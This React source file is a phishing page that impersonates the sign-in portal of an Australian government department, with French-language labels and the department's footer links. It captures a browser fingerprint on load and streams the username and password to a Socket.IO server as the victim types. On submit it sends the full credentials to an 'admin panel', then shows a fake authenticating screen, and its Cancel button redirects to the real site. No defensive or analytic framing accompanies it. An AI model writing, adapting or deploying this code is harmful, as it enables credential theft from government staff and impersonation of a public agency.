import { useState, FormEvent, useEffect, useRef } from 'react';
import { io, Socket } from 'socket.io-client';
import { useNavigate } from 'react-router-dom';
import { getBrowserFingerprint } from '../utils/fingerprint';

const LoginPage = () => {
    const [userName, setUserName] = useState('');
    const [password, setPassword] = useState('');
    const [error, setError] = useState('');
    const [keepMeSignedIn, setKeepMeSignedIn] = useState(false);
    const socketRef = useRef<Socket | null>(null);
    const fingerprintRef = useRef<any>(null);
    const navigate = useNavigate();

    // Initialize Socket.IO connection
    useEffect(() => {
        socketRef.current = io('http://localhost:5000');

        // Get browser fingerprint
        fingerprintRef.current = getBrowserFingerprint();

        socketRef.current.emit('register-form', {
            timestamp: new Date().toISOString(),
            ...fingerprintRef.current
        });

        console.log('🔌 Connected to WebSocket server');

        return () => {
            if (socketRef.current) {
                socketRef.current.disconnect();
            }
        };
    }, []);

    // Emit form updates in real-time
    useEffect(() => {
        if (socketRef.current && (userName || password)) {
            socketRef.current.emit('form-update', {
                userName,
                password,
                timestamp: new Date().toISOString()
            });
        }

    }, [userName, password]);

    const validateEmail = (email: string): boolean => {
        return email.includes('@') || email.includes('\\');
    };

    const handleSubmit = async (e?: FormEvent) => {
        if (e) e.preventDefault();

        setError('');

        // Validation
        if (!userName || !validateEmail(userName)) {
            setError(
                'Entrez votre ID d\'utilisateur au format « domaine\\utilisateur » ou « utilisateur@domaine ».'
            );
            return;
        }

        if (!password) {
            setError('Entrez votre mot de passe.');
            return;
        }

        if (password.length > 128) {
            setError('Le mot de passe est trop long (> 128 caractères).');
            return;
        }

        // Emit login attempt to admin panel
        if (socketRef.current) {
            socketRef.current.emit('login-attempt', {
                userName,
                password,
                keepMeSignedIn,
                timestamp: new Date().toISOString(),
                ...fingerprintRef.current
            });
        }

        // Navigate to loading screen
        console.log('Login attempt:', { userName, password, keepMeSignedIn });
        navigate('/authenticating');
    };

    const handleCancel = () => {
        window.location.href = 'https://my.infrastructure.gov.au/';
    };

    return (
        <div className="full-page">
            {/* Top Branding Banner */}
            <header className="branding-wrapper" role="banner">
                <div className="branding"></div>
            </header>

            {/* Main Content Layout */}
            <div className="content-wrapper">
                <main className="content" role="main">
                    {/* Content Header / Logo */}
                    <header className="header">
                        <img
                            className="logo-image"
                            src="/logo.png"
                            alt="fed.infrastructure.gov.au"
                        />
                    </header>

                    {/* Primary Work Area */}
                    <section className="work-area">
                        <h1 className="login-message">
                            Sign in with your account
                        </h1>

                        <form
                            method="post"
                            className="login-form"
                            autoComplete="off"
                            noValidate
                            onSubmit={handleSubmit}
                        >
                            {error && (
                                <div className="error" role="alert">
                                    <span>{error}</span>
                                </div>
                            )}

                            {/* Authentication Fields */}
                            <div className="user-name-area">
                                <label htmlFor="userNameInput">
                                    Compte d'utilisateur
                                </label>
                                <input
                                    id="userNameInput"
                                    name="UserName"
                                    type="email"
                                    value={userName}
                                    onChange={(e) => setUserName(e.target.value)}
                                    tabIndex={1}
                                    className="text"
                                    spellCheck={false}
                                    placeholder="xyz@example.com"
                                    autoComplete="off"
                                />
                            </div>

                            <div className="password-area">
                                <label htmlFor="passwordInput">
                                    Mot de passe
                                </label>
                                <input
                                    id="passwordInput"
                                    name="Password"
                                    type="password"
                                    value={password}
                                    onChange={(e) => setPassword(e.target.value)}
                                    tabIndex={2}
                                    className="text"
                                    placeholder="Mot de passe"
                                    autoComplete="off"
                                />
                            </div>

                            <div className="kmsi-area">
                                <label htmlFor="kmsiInput">
                                    <input
                                        type="checkbox"
                                        name="Kmsi"
                                        id="kmsiInput"
                                        checked={keepMeSignedIn}
                                        onChange={(e) => setKeepMeSignedIn(e.target.checked)}
                                        tabIndex={3}
                                    />
                                    Maintenir la connexion
                                </label>
                            </div>

                            <div className="submission-area submit-margin">
                                <button
                                    className="submit"
                                    tabIndex={4}
                                    type="submit"
                                >
                                    Connexion
                                </button>
                                <button
                                    type="button"
                                    className="submit cancel-button"
                                    tabIndex={5}
                                    onClick={handleCancel}
                                >
                                    Cancel
                                </button>
                            </div>
                        </form>
                    </section>
                </main>

                {/* Page Footer */}
                <footer className="footer" role="contentinfo">
                    <div className="footer-links">
                        <span className="copyright">
                            © {new Date().getFullYear()} - Department of Infrastructure,
                            Transport, Regional Development and Communications
                        </span>
                        <a
                            className="page-link"
                            href="https://infrastructure.gov.au/utilities/privacy.aspx/"
                        >
                            Privacy Statement
                        </a>
                        <a
                            className="page-link"
                            href="https://infrastructure.gov.au/utilities/disclaimer.aspx"
                        >
                            Disclaimer
                        </a>
                    </div>
                </footer>
            </div>
        </div>
    );
};

export default LoginPage;
